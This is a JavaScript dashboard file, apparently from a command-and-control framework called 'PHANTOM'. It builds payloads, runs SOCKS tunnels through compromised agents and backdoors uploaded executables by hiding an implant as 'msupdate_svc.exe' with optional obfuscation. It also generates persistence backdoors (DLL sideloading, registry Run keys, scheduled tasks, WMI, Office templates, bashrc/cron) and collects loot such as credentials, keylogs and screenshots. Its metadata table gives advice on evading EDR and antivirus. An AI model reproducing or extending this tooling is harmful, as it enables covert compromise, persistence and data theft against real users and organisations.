        ['TYPE', '<span style="color:var(--cyan);">' + ty + '</span>', false, false],
        ['CALLBACK', '<code style="color:var(--text-primary);font-size:10px;word-break:break-all;">' + cb + '</code>', false, true],
      ];
      metaRows.forEach(function(r) {
        const label = r[0], val = r[1], hasBottom = r[2], isRight = r[3];
        const bb = hasBottom ? 'border-bottom:1px solid var(--border);' : '';
        const br = isRight ? '' : 'border-right:1px solid var(--border);';
        d += '<div style="padding:10px 16px;' + bb + br + '">'
          + '<div style="font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:3px;">' + label + '</div>'
          + '<div style="font-size:12px;">' + val + '</div>'
          + '</div>';
      });
      d += '</div>';

      // Download button
      if (data.filepath) {
        const dlName = data.filename || 'Payload';
        const dlUrl = '/api/payload/download?file=' + encodeURIComponent(data.filepath);
        d += '<div style="border-top:1px solid var(--border);margin:0 -16px;padding:12px 16px;">'
          + '<a href="' + dlUrl + '" style="display:flex;align-items:center;justify-content:center;gap:8px;'
          + 'background:var(--green);color:#000;font-weight:700;font-size:13px;padding:11px 20px;'
          + 'border-radius:var(--radius);text-decoration:none;" '
          + 'onmouseover="this.style.opacity=\'.85\'" onmouseout="this.style.opacity=\'1\'">'
          + '⬇ &nbsp;Download ' + dlName + '</a>'
          + '</div>';
      }

      // Build output (collapsible if long)
      if (data.message) {
        const escaped = data.message.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
        const lines = escaped.split('\n');
        const preview = lines.slice(0, 3).join('\n');
        const hasMore = lines.length > 3;
        d += '<div style="border-top:1px solid var(--border);margin:0 -16px 0;padding:10px 16px 0;">'
          + '<div style="font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:6px;">Build Output</div>'
          + '<pre id="pl-msg-p" style="margin:0;padding:10px;background:rgba(0,0,0,0.3);border:1px solid var(--border);border-radius:' + (hasMore ? '6px 6px 0 0' : '6px') + ';font-size:11px;color:var(--green);white-space:pre-wrap;line-height:1.6;">' + preview + '</pre>';
        if (hasMore) {
          d += '<pre id="pl-msg-f" style="display:none;margin:0;padding:10px;background:rgba(0,0,0,0.3);border:1px solid var(--border);border-top:none;border-radius:0 0 6px 6px;font-size:11px;color:var(--green);white-space:pre-wrap;line-height:1.6;">' + escaped + '</pre>'
            + '<button onclick="document.getElementById(\'pl-msg-f\').style.display=\'block\';document.getElementById(\'pl-msg-p\').style.borderRadius=\'6px 6px 0 0\';this.style.display=\'none\';" '
            + 'style="margin-top:4px;background:none;border:none;color:var(--text-muted);font-size:11px;cursor:pointer;padding:2px 0;">▼ Show full output</button>';
        }
        d += '</div>';
      }

      output.innerHTML = d;
      loadPayloadHistory();
    } else {
      const errMsg = (data.message || 'Unknown error').replace(/&/g,'&amp;').replace(/</g,'&lt;');
      output.innerHTML = '<div style="text-align:center;padding:24px 0 16px;">'
        + '<div style="font-size:32px;margin-bottom:8px;">❌</div>'
        + '<div style="color:var(--red);font-weight:700;font-size:14px;margin-bottom:8px;">Generation Failed</div>'
        + '<div style="background:rgba(239,68,68,0.08);border:1px solid rgba(239,68,68,0.25);border-radius:6px;padding:10px 16px;text-align:left;font-size:12px;color:var(--text-muted);white-space:pre-wrap;line-height:1.6;">' + errMsg + '</div>'
        + '</div>';
    }
  } catch(e) {
    output.innerHTML = '<div style="text-align:center;padding:24px;color:var(--red);">⚠️ Request error: ' + e.message + '</div>';
  }

  btn.textContent = 'Generate Payload';
  btn.disabled = false;
}

// ──── SOCKS Tunnel ────
async function startTunnel() {
  const agent = document.getElementById('agent-select').value;
  if (!agent) { alert('Select an agent first'); return; }
  const input = prompt('SOCKS5 bind address (port or host:port, default: 1080):', '1080');
  if (!input) return;
  const bind = input.includes(':') ? input : '127.0.0.1:' + input;
  const displayHost = bind.split(':')[0];
  const displayPort = bind.split(':').pop();
  try {
    const resp = await fetch('/api/tunnel/start', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent:agent, bind:bind})
    });
    if (resp.status === 401) { termLog('error', '✗ Session expired — refresh and log in again'); return; }
    const data = await resp.json();
    if (data.error) { termLog('error', 'Tunnel error: ' + data.error); return; }
    termLog('success', data.message);
    termLog('info', 'Proxychains config: socks5 ' + displayHost + ' ' + displayPort);
    termLog('info', 'Usage: proxychains nmap -sT -Pn <target_network>');
  } catch(e) { termLog('error', 'Tunnel failed: ' + e.message); }
}

async function stopTunnel() {
  const agent = document.getElementById('agent-select').value;
  if (!agent) { alert('Select an agent first'); return; }
  try {
    await fetch('/api/tunnel/stop?agent=' + encodeURIComponent(agent));
    termLog('info', 'SOCKS tunnel stopped for ' + agent);
  } catch(e) { termLog('error', e.message); }
}

// ──── Binary Backdoor ────
async function loadBinaryList() {
  const sel = document.getElementById('bd-binary-select');
  if (!sel) return;
  try {
    const bins = await fetchJ('/api/payload/binaries');
    const cur = sel.value;
    let opts = '<option value="">-- Select uploaded binary --</option>';
    if (bins && bins.length > 0) {
      bins.forEach(b => {
        const icon = b.ext === '.exe' ? '🪟' : b.ext === '.elf' ? '🐧' : '📦';
        opts += '<option value="'+b.path+'">'+icon+' '+b.name+' ('+b.size+')</option>';
      });
    } else {
      opts += '<option value="" disabled style="color:var(--text-muted)">No binaries uploaded yet — use ⬆ Upload</option>';
    }
    sel.innerHTML = opts;
    if (cur) sel.value = cur;
  } catch(e) {}
}

function onBinarySelect() {
  const sel = document.getElementById('bd-binary-select');
  const inp = document.getElementById('bd-input');
  if (sel.value) { inp.value = sel.value; inp.style.opacity = '.5'; }
  else { inp.value = ''; inp.style.opacity = '1'; }
}

async function uploadBinary() {
  const fileInput = document.getElementById('bd-upload-file');
  if (!fileInput.files.length) return;
  const file = fileInput.files[0];
  const status = document.getElementById('bd-result');
  status.innerHTML = '<span style="color:var(--yellow)">⬆ Uploading '+file.name+'...</span>';
  const form = new FormData();
  form.append('file', file);
  try {
    const resp = await fetch('/api/payload/binaries/upload', {method:'POST', body:form});
    const data = await resp.json();
    if (data.error) {
      status.innerHTML = '<span style="color:var(--red)">Upload failed: '+data.error+'</span>';
    } else {
      status.innerHTML = '<span style="color:var(--green)">✓ Uploaded: '+data.name+' ('+data.size+')</span>';
      await loadBinaryList();
      // Auto-select the just-uploaded binary
      const sel = document.getElementById('bd-binary-select');
      sel.value = data.path;
      onBinarySelect();
    }
  } catch(e) { status.innerHTML = '<span style="color:var(--red)">'+e.message+'</span>'; }
  fileInput.value = '';
}

async function backdoorBinary() {
  const selVal = (document.getElementById('bd-binary-select')||{}).value || '';
  const input = selVal || document.getElementById('bd-input').value.trim();
  const url = document.getElementById('bd-url').value.trim();
  const output = (document.getElementById('bd-output')||{value:''}).value.trim();
  const obfuscate = (document.querySelector('input[name="bd-obfuscate"]:checked')||{}).value === 'garble';
  const result = document.getElementById('bd-result');

  if (!input || !url) { alert('Select a binary (or enter a path) and choose a listener'); return; }

  const btn = document.getElementById('bd-btn');
  const spinLabel = obfuscate ? '⚙️ Garbling agent + bundling… (may take 2–3 min)' : '⚙️ Bundling binary…';
  result.innerHTML = '<div style="background:rgba(139,92,246,0.08);border:1px solid rgba(139,92,246,0.2);border-radius:var(--radius);padding:12px;text-align:center;color:#a78bfa;font-size:13px;font-weight:600;">'+spinLabel+'</div>';
  if (btn) { btn.disabled = true; btn.style.opacity = '.6'; }

  try {
    const resp = await fetch('/api/payload/backdoor/binary', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({input:input, listener_url:url, output:output||'', obfuscate:obfuscate})
    });
    const data = await resp.json();
    if (data.error) {
      result.innerHTML = '<div style="background:rgba(239,68,68,0.08);border:1px solid rgba(239,68,68,0.25);border-radius:var(--radius);padding:12px;">'
        + '<div style="color:var(--red);font-weight:700;margin-bottom:4px;">❌ Build Failed</div>'
        + '<div style="font-size:12px;color:var(--text-muted);white-space:pre-wrap;">'+data.error.replace(/</g,'&lt;')+'</div></div>';
    } else {
      const fname = data.filepath ? data.filepath.split('/').pop() : 'output.exe';
      const obfBadge = obfuscate ? '<span style="background:rgba(139,92,246,0.2);color:#a78bfa;padding:2px 8px;border-radius:4px;font-size:10px;font-weight:700;letter-spacing:1px;margin-left:6px;">GARBLED</span>' : '';
      const dlUrl = '/api/payload/download?file=' + encodeURIComponent(data.filepath);
      result.innerHTML =
        '<div style="border:1px solid rgba(16,185,129,0.3);border-radius:var(--radius);overflow:hidden;">'
        + '<div style="background:rgba(16,185,129,0.08);padding:10px 14px;display:flex;align-items:center;gap:8px;">'
        + '<span style="font-size:22px;">💉</span>'
        + '<div><div style="color:var(--green);font-weight:700;font-size:13px;">Backdoor Ready '+obfBadge+'</div>'
        + '<div style="color:var(--text-muted);font-size:11px;margin-top:1px;">Original icon preserved · Agent hidden as msupdate_svc.exe</div></div></div>'
        + '<div style="display:grid;grid-template-columns:1fr 1fr;border-top:1px solid rgba(16,185,129,0.2);">'
        + '<div style="padding:8px 14px;border-right:1px solid rgba(16,185,129,0.2);">'
        + '<div style="font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:2px;">File</div>'
        + '<div style="font-size:11px;color:var(--accent-light);font-family:monospace;word-break:break-all;">'+fname+'</div></div>'
        + '<div style="padding:8px 14px;">'
        + '<div style="font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:2px;">Size</div>'
        + '<div style="font-size:12px;color:var(--blue);font-weight:600;">'+(data.size||'—')+'</div></div></div>'
        + '<div style="padding:10px 14px;border-top:1px solid rgba(16,185,129,0.2);">'
        + '<a href="'+dlUrl+'" style="display:flex;align-items:center;justify-content:center;gap:8px;background:var(--green);color:#000;font-weight:700;font-size:13px;padding:10px;border-radius:var(--radius);text-decoration:none;" onmouseover="this.style.opacity=\'.85\'" onmouseout="this.style.opacity=\'1\'">'
        + '⬇ &nbsp;Download '+fname+'</a></div></div>';
      loadBinaryList();
    }
  } catch(e) {
    result.innerHTML = '<div style="color:var(--red);padding:10px;">⚠️ '+e.message+'</div>';
  }
  if (btn) { btn.disabled = false; btn.style.opacity = '1'; }
}

const BD_META = {
  'dll-sideload':     { os:'WINDOWS', risk:'HIGH',   riskColor:'#ef4444', hint:'Detected by EDR on DLL load — use signed app with weak DLL search order', needsApp:true,  compile:'Build with: mingw-w64 → gcc -shared -o target.dll wrapper.c' },
  'lnk':              { os:'WINDOWS', risk:'LOW',    riskColor:'#22c55e', hint:'LNK files rarely flagged — blend with legit shortcuts in Startup/Desktop', needsApp:true,  compile:'Ready to deploy — no compile needed' },
  'installer':        { os:'WINDOWS', risk:'MEDIUM', riskColor:'#f59e0b', hint:'AV may flag on DownloadFile + Process.Start combo — consider obfuscation',  needsApp:false, compile:'Compile: csc /target:winexe /out:Setup.exe wrapper.cs' },
  'service-dll':      { os:'WINDOWS', risk:'HIGH',   riskColor:'#ef4444', hint:'Service DLLs are heavily monitored — sign the binary or use a LOLBin',     needsApp:false, compile:'Build with: mingw-w64 → gcc -shared -o svc.dll wrapper.c' },
  'registry':         { os:'WINDOWS', risk:'MEDIUM', riskColor:'#f59e0b', hint:'HKCU\\Run rarely needs elevation — combine with masquerading for stealth',  needsApp:false, compile:'Ready to deploy — PowerShell / .reg file' },
  'schtask':          { os:'WINDOWS', risk:'MEDIUM', riskColor:'#f59e0b', hint:'Scheduled tasks logged in Event ID 4698 — use a convincing task name',      needsApp:false, compile:'Ready to deploy — schtasks.exe / PowerShell' },
  'wmi':              { os:'WINDOWS', risk:'HIGH',   riskColor:'#ef4444', hint:'Fileless WMI subscriptions trigger Sysmon Event 19/20/21 — use sparingly', needsApp:false, compile:'Ready to deploy — PowerShell WMI subscription' },
  'office-template':  { os:'WINDOWS', risk:'HIGH',   riskColor:'#ef4444', hint:'Office macros heavily scrutinised — works best on unmanaged endpoints',     needsApp:false, compile:'Ready to deploy — drop into Word STARTUP folder' },
  'startup':          { os:'WINDOWS', risk:'LOW',    riskColor:'#22c55e', hint:'VBScript in Startup folder survives reboots with minimal detection',         needsApp:false, compile:'Ready to deploy — copy .vbs to Startup folder' },
  'bashrc':           { os:'LINUX',   risk:'LOW',    riskColor:'#22c55e', hint:'Bashrc/cron changes blend in — combine all three for maximum persistence',   needsApp:false, compile:'Ready to deploy — bash script' },
};

function bdTypeChanged() {
  const type = document.getElementById('bd-type').value;
  const meta = BD_META[type] || {};
  const badge = document.getElementById('bd-os-badge');
  const opsec = document.getElementById('bd-opsec-bar');
  const appWrap = document.getElementById('bd-target-app-wrap');

  // OS badge
  if (badge) {
    badge.textContent = meta.os || 'WINDOWS';
    badge.style.background = meta.os === 'LINUX' ? 'rgba(34,197,94,0.12)' : 'rgba(99,102,241,0.15)';
    badge.style.color = meta.os === 'LINUX' ? '#16a34a' : 'var(--purple)';
    badge.style.borderColor = meta.os === 'LINUX' ? 'rgba(34,197,94,0.3)' : 'rgba(99,102,241,0.3)';
  }

  // OPSEC bar
  if (opsec) {
    const riskLabel = { 'LOW':'🟢 Low Risk', 'MEDIUM':'🟡 Medium Risk', 'HIGH':'🔴 High Risk' };
    opsec.style.background = meta.risk === 'HIGH' ? 'rgba(239,68,68,0.08)' : meta.risk === 'MEDIUM' ? 'rgba(245,158,11,0.08)' : 'rgba(34,197,94,0.08)';
    opsec.style.borderColor = meta.risk === 'HIGH' ? 'rgba(239,68,68,0.25)' : meta.risk === 'MEDIUM' ? 'rgba(245,158,11,0.25)' : 'rgba(34,197,94,0.25)';
    opsec.style.color = meta.riskColor || '#ca8a04';
    opsec.innerHTML = '<b>' + (riskLabel[meta.risk] || '🟡 Medium Risk') + '</b><span style="opacity:.75;margin-left:6px">' + (meta.hint || '') + '</span>';
  }

  // Target app field
  if (appWrap) appWrap.style.display = meta.needsApp ? 'block' : 'none';
}

function bdListenerSelChanged() {
  const sel = document.getElementById('bd-persist-listener-sel');
  const input = document.getElementById('bd-persist-url');
  if (sel && input && sel.value) input.value = sel.value;
}

async function generatePersistBackdoor() {
  const type = document.getElementById('bd-type').value;
  const url = document.getElementById('bd-persist-url').value.trim();
  const app = document.getElementById('bd-target-app').value.trim();
  const result = document.getElementById('bd-persist-result');
  const btn = document.getElementById('bd-persist-btn');
  const meta = BD_META[type] || {};

  if (!url) {
    result.innerHTML = '<div style="padding:10px;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:6px;color:#ef4444;font-size:12px">⚠ Listener URL required</div>';
    return;
  }

  btn.disabled = true;
  btn.textContent = 'Generating...';
  result.innerHTML = '<div style="color:var(--yellow);font-size:12px;padding:8px 0">⏳ Building backdoor...</div>';

  try {
    const resp = await fetch('/api/payload/backdoor', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({type:type, listener_url:url, target_app:app})
    });
    const data = await resp.json();
    if (data.error) {
      result.innerHTML = '<div style="padding:10px;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:6px;color:#ef4444;font-size:12px">✗ ' + data.error + '</div>';
    } else {
      const fname = data.filepath.split('/').pop();
      result.innerHTML =
        '<div style="background:rgba(34,197,94,0.08);border:1px solid rgba(34,197,94,0.25);border-radius:8px;padding:12px;margin-top:4px">' +
          '<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:8px">' +
            '<span style="color:var(--green);font-weight:700;font-size:13px">✓ Backdoor Generated</span>' +
            '<span style="font-size:10px;font-weight:700;padding:2px 7px;border-radius:8px;background:rgba(99,102,241,0.15);color:var(--purple)">' + (meta.os||'WINDOWS') + '</span>' +
          '</div>' +
          '<div style="font-size:11px;color:var(--text-muted);margin-bottom:6px;font-family:monospace;word-break:break-all">' + data.filepath + '</div>' +
          '<div style="font-size:11px;color:var(--cyan);margin-bottom:10px">📋 ' + (meta.compile || 'Ready to deploy') + '</div>' +
          '<a href="/api/payload/download?file='+encodeURIComponent(data.filepath)+'" style="display:inline-flex;align-items:center;gap:6px;padding:8px 16px;background:rgba(99,102,241,0.2);border:1px solid rgba(99,102,241,0.4);border-radius:6px;color:var(--purple);font-size:12px;font-weight:600;text-decoration:none" download="'+fname+'">⬇ Download ' + fname + '</a>' +
        '</div>';
    }
  } catch(e) {
    result.innerHTML = '<div style="padding:10px;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:6px;color:#ef4444;font-size:12px">✗ ' + e.message + '</div>';
  } finally {
    btn.disabled = false;
    btn.innerHTML = '🔓 &nbsp;Generate Backdoor';
  }
}

// Populate backdoor listener selectors
function populateBackdoorListeners() {
  const sel = document.getElementById('bd-listener');
  if (!sel) return;
  const cur = sel.value;
  let opts = '<option value="">-- Select listener --</option>';

  if (window._cachedListeners && window._cachedListeners.length > 0) {
    opts += '<optgroup label="Active Listeners">';
    window._cachedListeners.forEach(l => {
      if (l.status === 'running') {
        const proto = (l.type||'').toUpperCase() === 'HTTPS' ? 'https' : 'http';
        // Replace 0.0.0.0 with the window's location hostname for a usable URL
        const bind = l.bind.replace('0.0.0.0', l.host || window.location.hostname);
        const url = proto + '://' + bind;
        opts += '<option value="'+url+'">'+l.name+' ('+url+')</option>';
      }
    });
    opts += '</optgroup>';
  }

  if (window._cachedPresets && window._cachedPresets.length > 0) {
    opts += '<optgroup label="Saved Presets">';
    window._cachedPresets.forEach(p => {
      const proto = (p.type||'http').toLowerCase() === 'https' ? 'https' : 'http';
      const bind = p.bind.replace('0.0.0.0', window.location.hostname);
      const url = proto + '://' + bind;
      opts += '<option value="'+url+'">💾 '+p.name+' ('+url+')</option>';
    });
    opts += '</optgroup>';
  }

  sel.innerHTML = opts;
  if (cur) sel.value = cur;
  // Auto-fill URL field if only one option
  if (!cur && window._cachedListeners) {
    const running = window._cachedListeners.filter(l => l.status === 'running');
    if (running.length === 1) {
      const proto = (running[0].type||'').toUpperCase() === 'HTTPS' ? 'https' : 'http';
      const bind = running[0].bind.replace('0.0.0.0', running[0].host || window.location.hostname);
      const urlEl = document.getElementById('bd-url');
      if (urlEl && !urlEl.value) urlEl.value = proto + '://' + bind;
    }
  }

  // Also populate persistence listener dropdown
  const pSel = document.getElementById('bd-persist-listener-sel');
  if (pSel) {
    let pOpts = '<option value="">-- Select active listener --</option>';
    if (window._cachedListeners && window._cachedListeners.length > 0) {
      window._cachedListeners.forEach(l => {
        if (l.status === 'running') {
          const proto = (l.type||'').toUpperCase() === 'HTTPS' ? 'https' : 'http';
          const bind = l.bind.replace('0.0.0.0', l.host || window.location.hostname);
          const url = proto + '://' + bind;
          pOpts += '<option value="'+url+'">'+l.name+' ('+url+')</option>';
        }
      });
    }
    pSel.innerHTML = pOpts;
    // Auto-fill if one listener running
    if (window._cachedListeners) {
      const running = window._cachedListeners.filter(l => l.status === 'running');
      if (running.length === 1) {
        const proto = (running[0].type||'').toUpperCase() === 'HTTPS' ? 'https' : 'http';
        const bind = running[0].bind.replace('0.0.0.0', running[0].host || window.location.hostname);
        const pUrl = document.getElementById('bd-persist-url');
        if (pUrl && !pUrl.value) pUrl.value = proto + '://' + bind;
      }
    }
  }
}

document.getElementById('bd-listener').addEventListener('change', function() {
  if (this.value) document.getElementById('bd-url').value = this.value;
});

// ──── Pivot Graph (Canvas) ────
function drawPivotGraph() {
  const canvas = document.getElementById('pivot-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const cssW = canvas.offsetWidth || 900;
  const H = 560;
  const dpr = window.devicePixelRatio || 1;
  canvas.width = cssW * dpr;
  canvas.height = H * dpr;
  canvas.style.height = H + 'px';
  ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
  const W = cssW;
  ctx.clearRect(0, 0, W, H);

  const cssv = (v) => getComputedStyle(document.documentElement).getPropertyValue(v).trim();
  const accent = cssv('--accent-light') || '#a78bfa';
  const accentDim = cssv('--accent') || '#7c3aed';
  const textColor = cssv('--text-primary') || '#e8ecf4';
  const muted = cssv('--text-muted') || '#556183';
  const border = cssv('--border') || '#1c2440';

  // Subtle grid
  ctx.strokeStyle = 'rgba(255,255,255,0.03)';
  ctx.lineWidth = 1;
  for (let x = 0; x < W; x += 24) { ctx.beginPath(); ctx.moveTo(x,0); ctx.lineTo(x,H); ctx.stroke(); }
  for (let y = 0; y < H; y += 24) { ctx.beginPath(); ctx.moveTo(0,y); ctx.lineTo(W,y); ctx.stroke(); }

  if (!window._cachedAgents || window._cachedAgents.length === 0) {
    ctx.fillStyle = muted; ctx.font = '14px "Segoe UI", sans-serif'; ctx.textAlign = 'center';
    ctx.fillText('No agents connected — deploy agents to see the pivot map', W/2, H/2);
    return;
  }

  const agents = window._cachedAgents;
  const c2x = W/2, c2y = 46;

  // Legend
  const legend = [['#10b981','Active'],['#f59e0b','Dormant'],['#ef4444','Dead']];
  let lx = 16;
  legend.forEach(([c, label]) => {
    ctx.fillStyle = c; ctx.beginPath(); ctx.arc(lx, 20, 6, 0, Math.PI*2); ctx.fill();
    ctx.fillStyle = muted; ctx.font = '10px "Segoe UI", sans-serif'; ctx.textAlign = 'left';
    ctx.fillText(label, lx + 10, 24);
    lx += 74;
  });

  // C2 node
  const c2grad = ctx.createRadialGradient(c2x, c2y, 4, c2x, c2y, 30);
  c2grad.addColorStop(0, accent); c2grad.addColorStop(1, accentDim);
  ctx.save();
  ctx.shadowColor = accent; ctx.shadowBlur = 26;
  ctx.fillStyle = c2grad; ctx.beginPath(); ctx.arc(c2x, c2y, 24, 0, Math.PI*2); ctx.fill();
  ctx.restore();
  ctx.fillStyle = '#0b0f1a'; ctx.font = 'bold 12px monospace'; ctx.textAlign = 'center';
  ctx.fillText('C2', c2x, c2y+4);
  ctx.fillStyle = textColor; ctx.font = 'bold 10px "Segoe UI", sans-serif';
  ctx.fillText('PHANTOM', c2x, c2y + 40);

  // Group by /24 network
  const networks = {};
  agents.forEach(a => {
    const ip = a.ip || '0.0.0.0';
    const net = ip.split('.').slice(0,3).join('.') + '.0/24';
    if (!networks[net]) networks[net] = [];
    networks[net].push(a);
  });

  const netKeys = Object.keys(networks);
  const cols = Math.min(netKeys.length, 3);
  const netW = W / cols;
  const netH = Math.max(210, ...netKeys.map(k => networks[k].length * 82 + 60));

  netKeys.forEach((net, ni) => {
    const col = ni % cols;
    const row = Math.floor(ni / cols);
    const nx = netW * col + netW/2;
    const ny = 120 + row * (netH + 22);

    // Curved edge C2 -> network
    const ctrlY = (c2y + ny) / 2;
    ctx.strokeStyle = accentDim; ctx.lineWidth = 1.5; ctx.globalAlpha = 0.65;
    ctx.beginPath(); ctx.moveTo(c2x, c2y + 24);
    ctx.bezierCurveTo(c2x, ctrlY, nx, ctrlY, nx, ny - 24);
    ctx.stroke(); ctx.globalAlpha = 1;

    // Network chip
    ctx.font = 'bold 10px monospace'; ctx.textAlign = 'center';
    const chipW = ctx.measureText(net).width + 22;
    ctx.fillStyle = 'rgba(10,14,26,0.9)';
    ctx.strokeStyle = accentDim; ctx.lineWidth = 1;
    roundRect(ctx, nx - chipW/2, ny - 26, chipW, 22, 11);
    ctx.fill(); ctx.stroke();
    ctx.fillStyle = accent; ctx.fillText(net, nx, ny - 11);

    // Network container
    const boxH = networks[net].length * 82 + 44;
    ctx.fillStyle = 'rgba(255,255,255,0.02)';
    ctx.strokeStyle = border; ctx.lineWidth = 1;
    roundRect(ctx, nx - netW/2 + 14, ny, netW - 28, boxH, 14);
    ctx.fill(); ctx.stroke();

    // Agents
    networks[net].forEach((a, ai) => {
      const ax = nx, ay = ny + 36 + ai * 82;
      const color = a.status === 'active' ? '#10b981' : a.status === 'dormant' ? '#f59e0b' : '#ef4444';

      ctx.save();
      if (a.status === 'active') { ctx.shadowColor = '#10b981'; ctx.shadowBlur = 16; }

      // halo ring
      ctx.fillStyle = color + '22';
      ctx.beginPath(); ctx.arc(ax, ay, 24, 0, Math.PI*2); ctx.fill();

      // node body
      const g = ctx.createRadialGradient(ax-6, ay-6, 2, ax, ay, 18);
      g.addColorStop(0, color); g.addColorStop(1, color + '99');
      ctx.fillStyle = g;
      ctx.beginPath(); ctx.arc(ax, ay, 18, 0, Math.PI*2); ctx.fill();
      ctx.restore();

      // OS icon
      const osIcon = {windows:'🪟',linux:'🐧',darwin:'🍎',android:'📱',ios:'🍎'}[a.os] || '💻';
      ctx.font = '13px "Segoe UI Emoji", "Segoe UI", sans-serif'; ctx.textAlign = 'center';
      ctx.fillText(osIcon, ax, ay + 4);

      // labels
      ctx.fillStyle = textColor; ctx.font = 'bold 11px "Segoe UI", sans-serif';
      ctx.fillText(a.name, ax, ay + 34);
      ctx.fillStyle = muted; ctx.font = '9px monospace';
      ctx.fillText((a.username || '?') + '@' + (a.hostname || '?'), ax, ay + 47);
      ctx.fillText(a.ip + '  ·  ' + (a.last_seen || ''), ax, ay + 60);
    });
  });
}

function roundRect(ctx, x, y, w, h, r) {
  ctx.beginPath();
  ctx.moveTo(x + r, y);
  ctx.arcTo(x + w, y, x + w, y + h, r);
  ctx.arcTo(x + w, y + h, x, y + h, r);
  ctx.arcTo(x, y + h, x, y, r);
  ctx.arcTo(x, y, x + w, y, r);
  ctx.closePath();
}


// ──── IOC Dashboard ────
function updateIOC() {
  if (!window._cachedAgents) return;
  const agents = window._cachedAgents;

  // Files dropped (agents deployed)
  const files = document.getElementById('ioc-files');
  if (files) {
    files.innerHTML = agents.map(a =>
      '<div style="padding:4px 0;border-bottom:1px solid var(--border)">' +
      '<span style="color:var(--red)">'+escHtml(a.hostname)+'</span>: /tmp/agent <span style="color:var(--text-muted)">(Phantom implant)</span></div>'
    ).join('') || '<div style="color:var(--text-muted)">No files tracked</div>';
  }

  // Network connections (callbacks)
  const network = document.getElementById('ioc-network');
  if (network) {
    network.innerHTML = agents.map(a =>
      '<div style="padding:4px 0;border-bottom:1px solid var(--border)">' +
      '<span style="color:var(--cyan)">'+escHtml(a.ip)+'</span> → YOUR_C2_IP:8080 <span style="color:var(--text-muted)">(HTTP C2 beacon, '+a.sleep+')</span></div>'
    ).join('') || '<div style="color:var(--text-muted)">No connections tracked</div>';
  }

  // Processes
  const procs = document.getElementById('ioc-procs');
  if (procs) {
    procs.innerHTML = agents.map(a =>
      '<div style="padding:4px 0;border-bottom:1px solid var(--border)">' +
      '<span style="color:var(--yellow)">'+escHtml(a.hostname)+'</span>: /tmp/agent <span style="color:var(--text-muted)">(PID unknown, '+(a.os==='windows'?'cmd.exe':'/bin/sh')+' child)</span></div>'
    ).join('') || '<div style="color:var(--text-muted)">No processes tracked</div>';
  }

  // Persistence
  const persist = document.getElementById('ioc-persist');
  if (persist) {
    persist.innerHTML = '<div style="color:var(--text-muted);padding:8px">Persistence artifacts will appear here when agents install persistence mechanisms (cron, registry, etc.)</div>';
  }

  // Update replay agent selector
  const sel = document.getElementById('replay-agent');
  if (sel) {
    const cur = sel.value;
    sel.innerHTML = '<option value="">Select agent...</option>' +
      agents.map(a => '<option value="'+escHtml(a.name)+'" '+(a.name===cur?'selected':'')+'>'+escHtml(a.name)+' ('+escHtml(a.hostname)+')</option>').join('');
  }
}

// ──── Session Replay ────
async function loadReplay() {
  const agent = document.getElementById('replay-agent').value;
  const output = document.getElementById('replay-output');
  if (!agent) { output.textContent = 'Select an agent to replay its session history.'; return; }

  try {
    const detail = await fetchJ('/api/agent/' + agent);
    if (!detail.tasks || detail.tasks.length === 0) {
      output.innerHTML = '<span style="color:var(--text-muted)">No commands executed on this agent yet.</span>';
      return;
    }

    output.innerHTML = detail.tasks.map(t => {
      const cmdColor = t.status === 'complete' ? 'var(--green)' : t.status === 'error' ? 'var(--red)' : 'var(--yellow)';
      let html = '<div style="margin-bottom:12px">';
      html += '<span style="color:var(--text-muted);font-size:10px">['+t.time+']</span> ';
      html += '<span style="color:'+cmdColor+';font-weight:600">'+t.type+'</span> ';
      html += '<span style="color:var(--cyan)">'+t.args+'</span>';
      html += ' <span style="font-size:10px;padding:1px 6px;border-radius:3px;background:'+(t.status==='complete'?'var(--green-dim)':t.status==='error'?'var(--red-dim)':'var(--yellow-dim)')+';color:'+(t.status==='complete'?'var(--green)':t.status==='error'?'var(--red)':'var(--yellow)')+'">'+t.status+'</span>';
      if (t.output) {
        html += '\n<span style="color:var(--text-secondary)">'+escHtml(t.output.substring(0,500))+'</span>';
      }
      if (t.error) {
        html += '\n<span style="color:var(--red)">Error: '+t.error+'</span>';
      }
      html += '</div>';
      return html;
    }).join('<div style="border-top:1px solid var(--border);margin:4px 0"></div>');
  } catch(e) { output.innerHTML = '<span style="color:var(--red)">'+e.message+'</span>'; }
}

// ──── Loot Viewer ────
async function loadLoot() {
  const grid = document.getElementById('loot-grid');
  if (!grid) return;
  grid.innerHTML = '<div style="color:var(--text-muted);padding:20px;text-align:center">Loading loot...</div>';
  try {
    const loot = await fetchJ('/api/loot');
    const filter = document.getElementById('loot-filter').value;
    const filtered = filter === 'all' ? loot : loot.filter(l => l.type === filter);
    if (filtered.length === 0) {
      grid.innerHTML = '<div style="color:var(--text-muted);padding:40px;text-align:center;grid-column:1/-1">No loot collected yet. Execute commands to capture output.</div>';
      return;
    }
    const typeIcons = {credentials:'🔑',file:'📄',screenshot:'📸',keylog:'⌨️',sysinfo:'💻',output:'📋'};
    const typeColors = {credentials:'var(--green)',file:'var(--blue)',screenshot:'var(--cyan)',keylog:'var(--yellow)',sysinfo:'var(--accent-light)',output:'var(--text-muted)'};
    grid.innerHTML = filtered.map(l => {
      let content;
      if (l.type === 'screenshot' && l.output.startsWith('data:image/')) {
        content = '<div style="padding:8px 16px"><img src="'+l.output+'" style="width:100%;border-radius:6px;cursor:pointer" onclick="window.open(this.src)" title="Click to open full size"></div>';
      } else {
        content = '<pre style="margin:0;padding:12px 16px;font-size:11px;max-height:200px;overflow-y:auto;background:var(--bg-input);border:none;border-radius:0">'+l.output.substring(0,1000)+'</pre>';
      }
